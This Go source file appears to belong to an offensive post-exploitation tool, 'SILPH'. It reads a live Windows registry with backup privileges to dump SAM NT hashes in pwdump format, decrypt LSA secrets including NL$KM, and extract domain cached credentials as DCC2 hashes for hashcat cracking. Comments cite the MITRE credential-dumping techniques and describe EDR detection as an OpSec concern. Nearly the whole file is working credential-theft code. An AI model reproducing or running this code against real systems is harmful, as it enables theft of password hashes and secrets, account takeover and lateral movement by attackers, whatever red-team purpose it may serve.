//go:build windows

package harvest

// SILPH live acquisition (Windows, SYSTEM-context) — the privileged edge that
// feeds the pure-Go decryptors in samdecrypt.go with real hive material.
//
// It reads the SYSKEY/bootkey from the four LSA subkey class-names, then uses
// backup-semantics opens (SeBackupPrivilege + REG_OPTION_BACKUP_RESTORE) to read
// the otherwise-ACL'd SAM and SECURITY hives directly from the live registry:
//   - SAM   → per-user NT hashes (pwdump lines)
//   - SECURITY\Policy\Secrets → LSA secrets (incl. NL$KM)
//   - SECURITY\Cache          → domain cached credentials → DCC2 (hashcat -m 2100)
//
// RUNTIME-UNVERIFIED (honesty contract): this file is compile-checked for
// windows/amd64 but has NOT been exercised on a live Windows host from this dev
// environment (arm64/darwin has no SAM/SECURITY hive). The registry-offset
// parsing of the "V" user record and the DCC2 iteration-count interpretation are
// the parts most likely to need a field fix; the crypto they feed is
// KAT-verified in samdecrypt_test.go. Reading SAM/SECURITY requires SYSTEM (or
// admin + the enabled SeBackupPrivilege performed here); without it the collector
// returns a clear privilege error rather than partial/fabricated output.
//
// OpSec: reading SAM/SECURITY via the registry is a high-signal action (EDR maps
// it to T1003.002/004/005). The loud warning in Collect states this up front.

import (
	"context"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"strconv"
	"strings"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

// emptyLM is the canonical "no LM hash" placeholder used in pwdump output.
const emptyLM = "aad3b435b51404eeaad3b435b51404ee"

// regOptionBackupRestore opens a key with backup semantics so SeBackupPrivilege
// grants read access to ACL-restricted hives (SAM/SECURITY).
const regOptionBackupRestore = 0x00000004

func collectSecrets(ctx context.Context, opt Options) ([]Finding, error) {
	var out []Finding
	var errs []string

	if err := enableBackupPrivilege(); err != nil {
		errs = append(errs, "privilege: could not enable SeBackupPrivilege (run as admin/SYSTEM): "+err.Error())
	}

	bootKey, err := readBootKey()
	if err != nil {
		return out, fmt.Errorf("bootkey (need SYSTEM to read SAM/SECURITY): %w", err)
	}

	if opt.SAM {
		f, e := collectSAM(bootKey, opt)
		out = append(out, f...)
		errs = append(errs, e...)
	}
	if opt.LSA || opt.DCC2 {
		f, e := collectLSAAndCache(bootKey, opt)
		out = append(out, f...)
		errs = append(errs, e...)
	}

	if err := ctx.Err(); err != nil {
		errs = append(errs, err.Error())
	}
	if len(errs) > 0 {
		return out, errors.New(strings.Join(errs, "; "))
	}
	return out, nil
}

// enableBackupPrivilege turns on SeBackupPrivilege for the current process token
// so backup-semantics registry opens can read SAM/SECURITY. It is best-effort:
// it only succeeds if the token already holds the privilege (admin/SYSTEM).
func enableBackupPrivilege() error {
	var token windows.Token
	if err := windows.OpenProcessToken(windows.CurrentProcess(),
		windows.TOKEN_ADJUST_PRIVILEGES|windows.TOKEN_QUERY, &token); err != nil {
		return err
	}
	defer token.Close()

	var luid windows.LUID
	name, err := windows.UTF16PtrFromString("SeBackupPrivilege")
	if err != nil {
		return err
	}
	if err := windows.LookupPrivilegeValue(nil, name, &luid); err != nil {
		return err
	}

	tp := windows.Tokenprivileges{
		PrivilegeCount: 1,
	}
	tp.Privileges[0] = windows.LUIDAndAttributes{
		Luid:       luid,
		Attributes: windows.SE_PRIVILEGE_ENABLED,
	}
	return windows.AdjustTokenPrivileges(token, false, &tp, 0, nil, nil)
}

// readBootKey assembles the SYSKEY/bootkey from the class-names of the four
// HKLM\SYSTEM\CurrentControlSet\Control\Lsa\{JD,Skew1,GBG,Data} subkeys.
func readBootKey() ([]byte, error) {
	subs := []string{"JD", "Skew1", "GBG", "Data"}
	classes := make([]string, len(subs))
	for i, sub := range subs {
		k, err := registry.OpenKey(registry.LOCAL_MACHINE,
			`SYSTEM\CurrentControlSet\Control\Lsa\`+sub, registry.READ)
		if err != nil {
			return nil, fmt.Errorf("open Lsa\\%s: %w", sub, err)
		}
		cls, err := keyClassName(k)
		k.Close()
		if err != nil {
			return nil, fmt.Errorf("class Lsa\\%s: %w", sub, err)
		}
		classes[i] = cls
	}
	return DeriveBootKey(classes[0], classes[1], classes[2], classes[3])
}

// keyClassName reads a registry key's class string (RegQueryInfoKey) — the LSA
// bootkey material is hidden there, not in a normal value.
func keyClassName(k registry.Key) (string, error) {
	buf := make([]uint16, 256)
	n := uint32(len(buf) - 1)
	err := windows.RegQueryInfoKey(windows.Handle(k), &buf[0], &n,
		nil, nil, nil, nil, nil, nil, nil, nil, nil)
	if err != nil {
		return "", err
	}
	return windows.UTF16ToString(buf[:n]), nil
}

// openBackupKey opens an HKLM subkey with backup semantics for privileged reads.
func openBackupKey(path string) (registry.Key, error) {
	p, err := windows.UTF16PtrFromString(path)
	if err != nil {
		return 0, err
	}
	var h windows.Handle
	err = windows.RegOpenKeyEx(windows.Handle(registry.LOCAL_MACHINE), p,
		regOptionBackupRestore, uint32(registry.READ), &h)
	if err != nil {
		return 0, err
	}
	return registry.Key(h), nil
}

// collectSAM extracts per-user NT hashes from the live SAM hive.
func collectSAM(bootKey []byte, opt Options) ([]Finding, []string) {
	var out []Finding
	var errs []string

	acct, err := openBackupKey(`SAM\SAM\Domains\Account`)
	if err != nil {
		return nil, []string{"sam: open Account: " + err.Error()}
	}
	defer acct.Close()

	fVal, _, err := acct.GetBinaryValue("F")
	if err != nil {
		return nil, []string{"sam: read F: " + err.Error()}
	}
	hbk, err := SAMHashedBootKey(bootKey, fVal)
	if err != nil {
		return nil, []string{"sam: hashed bootkey: " + err.Error()}
	}

	users, err := openBackupKey(`SAM\SAM\Domains\Account\Users`)
	if err != nil {
		return nil, []string{"sam: open Users: " + err.Error()}
	}
	defer users.Close()

	names, err := users.ReadSubKeyNames(-1)
	if err != nil {
		return nil, []string{"sam: enum users: " + err.Error()}
	}

	for _, name := range names {
		if name == "Names" {
			continue
		}
		rid64, err := strconv.ParseUint(name, 16, 32)
		if err != nil {
			continue // not a RID subkey
		}
		rid := uint32(rid64)

		uk, err := openBackupKey(`SAM\SAM\Domains\Account\Users\` + name)
		if err != nil {
			continue
		}
		v, _, err := uk.GetBinaryValue("V")
		uk.Close()
		if err != nil {
			continue
		}

		hashStruct, username, ok := parseVUserRecord(v)
		if !ok {
			continue
		}
		nt, err := DecryptUserHash(hbk, rid, hashStruct, true)
		if err != nil {
			if err == errNoHash {
				continue
			}
			errs = append(errs, fmt.Sprintf("sam: rid %d: %v", rid, err))
			continue
		}
		ntHex := hex.EncodeToString(nt)

		f := Finding{
			Collector: CollectorSecrets,
			Type:      "sam_nt_hash",
			Path:      `HKLM\SAM\...\Users\` + name,
			Detail:    fmt.Sprintf("%s (RID %d)", username, rid),
			Preview:   mask(ntHex),
		}
		if opt.Full {
			f.Value = fmt.Sprintf("%s:%d:%s:%s:::", username, rid, emptyLM, ntHex)
		}
		out = append(out, f)
	}
	return out, errs
}

// parseVUserRecord extracts the encrypted NT-hash struct and the account name
// from a SAM "V" record. Offsets are relative to the 0xCC data base (the
// long-documented SAM V layout). RUNTIME-UNVERIFIED — see file header.
func parseVUserRecord(v []byte) (hashStruct []byte, username string, ok bool) {
	const base = 0xCC
	if len(v) < base {
		return nil, "", false
	}
	unOff := int(binary.LittleEndian.Uint32(v[0x0c:0x10])) + base
	unLen := int(binary.LittleEndian.Uint32(v[0x10:0x14]))
	username = utf16LEString(v, unOff, unLen)

	ntOff := int(binary.LittleEndian.Uint32(v[0xa8:0xac])) + base
	ntLen := int(binary.LittleEndian.Uint32(v[0xac:0xb0]))
	if ntLen == 0 || ntOff < 0 || ntOff+ntLen > len(v) {
		return nil, username, false
	}
	return v[ntOff : ntOff+ntLen], username, true
}

// collectLSAAndCache extracts LSA secrets (incl. NL$KM) and, from NL$KM, the
// domain cached credentials as DCC2 records.
func collectLSAAndCache(bootKey []byte, opt Options) ([]Finding, []string) {
	var out []Finding
	var errs []string

	polK, err := openBackupKey(`SECURITY\Policy\PolEKList`)
	if err != nil {
		return nil, []string{"lsa: open PolEKList (legacy pre-Vista hives unsupported): " + err.Error()}
	}
	polData, _, err := polK.GetBinaryValue("")
	polK.Close()
	if err != nil {
		return nil, []string{"lsa: read PolEKList: " + err.Error()}
	}
	lsaKey, err := LSAKeyFromPolEKList(bootKey, polData)
	if err != nil {
		return nil, []string{"lsa: derive LSA key: " + err.Error()}
	}

	var nlkm []byte
	secretsK, err := openBackupKey(`SECURITY\Policy\Secrets`)
	if err != nil {
		return nil, []string{"lsa: open Secrets: " + err.Error()}
	}
	secretNames, _ := secretsK.ReadSubKeyNames(-1)
	secretsK.Close()

	for _, sname := range secretNames {
		ck, err := openBackupKey(`SECURITY\Policy\Secrets\` + sname + `\CurrVal`)
		if err != nil {
			continue
		}
		cv, _, err := ck.GetBinaryValue("")
		ck.Close()
		if err != nil || len(cv) == 0 {
			continue
		}
		secret, err := DecryptLSASecretModern(lsaKey, cv)
		if err != nil {
			continue
		}
		if sname == "NL$KM" {
			nlkm = secret
		}
		if opt.LSA {
			f := Finding{
				Collector: CollectorSecrets,
				Type:      "lsa_secret",
				Path:      `HKLM\SECURITY\Policy\Secrets\` + sname,
				Encrypted: false,
				Detail:    sname,
				Preview:   fmt.Sprintf("%d-byte secret", len(secret)),
			}
			if opt.Full {
				f.Value = "hex:" + hex.EncodeToString(secret)
			}
			out = append(out, f)
		}
	}

	if opt.DCC2 {
		if nlkm == nil {
			errs = append(errs, "dcc2: NL$KM secret not recovered (no cached creds decryptable)")
		} else {
			out = append(out, collectDCC2(nlkm, opt)...)
		}
	}
	return out, errs
}

// collectDCC2 decrypts the domain cached credential records under SECURITY\Cache.
func collectDCC2(nlkm []byte, opt Options) []Finding {
	var out []Finding
	cacheK, err := openBackupKey(`SECURITY\Cache`)
	if err != nil {
		return nil
	}
	defer cacheK.Close()

	iter := 10240
	if v, _, err := cacheK.GetIntegerValue("NL$IterationCount"); err == nil && v > 0 {
		// Windows stores either the literal count or a *1024 scale factor.
		// RUNTIME-UNVERIFIED interpretation (see file header).
		if v > 10240 {
			iter = int(v) & 0xfffffc00
		} else {
			iter = int(v) * 1024
		}
	}

	valNames, _ := cacheK.ReadValueNames(-1)
	for _, vn := range valNames {
		if vn == "NL$Control" || vn == "NL$IterationCount" {
			continue
		}
		rec, _, err := cacheK.GetBinaryValue(vn)
		if err != nil || len(rec) < 96 {
			continue
		}
		if isZero(rec[:96]) {
			continue // empty cache slot
		}
		d, err := DecryptDCC2(nlkm, rec, iter)
		if err != nil {
			continue
		}
		f := Finding{
			Collector: CollectorSecrets,
			Type:      "dcc2_mscachev2",
			Path:      `HKLM\SECURITY\Cache\` + vn,
			Encrypted: true, // still needs offline PBKDF2 cracking (hashcat -m 2100)
			Detail:    d.Username,
			Preview:   fmt.Sprintf("$DCC2$%d#%s#%s", d.Iterations, d.Username, mask(d.HashHex)),
		}
		if opt.Full {
			f.Value = FormatDCC2(d)
		}
		out = append(out, f)
	}
	return out
}

func isZero(b []byte) bool {
	for _, x := range b {
		if x != 0 {
			return false
		}
	}
	return true
}
